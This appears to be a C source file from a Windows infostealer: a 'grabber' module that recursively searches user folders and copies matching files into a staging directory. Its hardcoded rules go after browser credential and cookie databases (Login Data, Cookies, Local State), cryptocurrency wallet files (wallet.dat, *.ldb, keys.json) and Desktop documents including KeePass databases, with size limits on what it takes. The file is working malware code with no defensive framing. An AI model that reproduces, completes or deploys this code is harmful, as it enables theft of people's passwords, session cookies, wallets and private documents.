#include "grabber.h"

#include <shlwapi.h>
#include <stdio.h>
#include <string.h>
#include <windows.h>

#include "util.h"

#pragma comment(lib, "shlwapi.lib")

typedef struct {
    const grab_rule *rule;
    const char *staging;
    const char *base;
    uint64_t total;
    unsigned files;
} walk_ctx;

static int matches(const grab_rule *r, const char *name) {
    for (int i = 0; r->patterns[i]; ++i) {
        if (PathMatchSpecA(name, r->patterns[i])) return 1;
    }
    return 0;
}

static void walk(walk_ctx *c, const char *dir, int depth) {
    if (depth > c->rule->depth) return;
    char pattern[MAX_PATH];
    snprintf(pattern, sizeof pattern, "%s\\*", dir);

    WIN32_FIND_DATAA fd;
    HANDLE h = FindFirstFileA(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return;
    do {
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0) continue;
        char full[MAX_PATH];
        util_join(full, sizeof full, dir, fd.cFileName);

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            walk(c, full, depth + 1);
            continue;
        }
        if (!matches(c->rule, fd.cFileName)) continue;

        uint64_t size = ((uint64_t)fd.nFileSizeHigh << 32) | fd.nFileSizeLow;
        if (size == 0 || size > (uint64_t)c->rule->max_file_kb * 1024) continue;
        if (c->total + size > (uint64_t)c->rule->max_total_kb * 1024) continue;

        char rel[MAX_PATH];
        snprintf(rel, sizeof rel, "%s%s", c->rule->name, full + strlen(c->base));
        char dst[MAX_PATH];
        util_join(dst, sizeof dst, c->staging, rel);
        if (util_copy_file(full, dst)) {
            c->total += size;
            c->files++;
        }
    } while (FindNextFileA(h, &fd));
    FindClose(h);
}

void grabber_run(const char *staging, char *log, size_t logn) {
    static const grab_rule rules[] = {
        {"browsers", "%LOCALAPPDATA%",
         {"Login Data", "Cookies", "Web Data", "Local State", "History", NULL},
         8192, 65536, 5},
        {"wallets", "%APPDATA%",
         {"wallet.dat", "*.ldb", "*.sqlite", "keys.json", NULL},
         4096, 32768, 6},
        {"documents", "%USERPROFILE%\\Desktop",
         {"*.txt", "*.pdf", "*.docx", "*.xlsx", "*.kdbx", NULL},
         16384, 32768, 2},
    };

    char expanded[MAX_PATH];
    walk_ctx ctx;
    size_t used = 0;
    int first = 1;
    for (size_t i = 0; i < sizeof rules / sizeof rules[0]; ++i) {
        util_expand(rules[i].folder, expanded, sizeof expanded);
        if (!util_exists(expanded)) continue;
        ctx.rule = &rules[i];
        ctx.staging = staging;
        ctx.base = expanded;
        ctx.total = 0;
        ctx.files = 0;
        walk(&ctx, expanded, 0);
        used += snprintf(log + used, logn > used ? logn - used : 0,
                         "%s[%s] %u files, %llu KB",
                         first ? "" : "  ", rules[i].name, ctx.files,
                         (unsigned long long)(ctx.total / 1024));
        first = 0;
    }
}
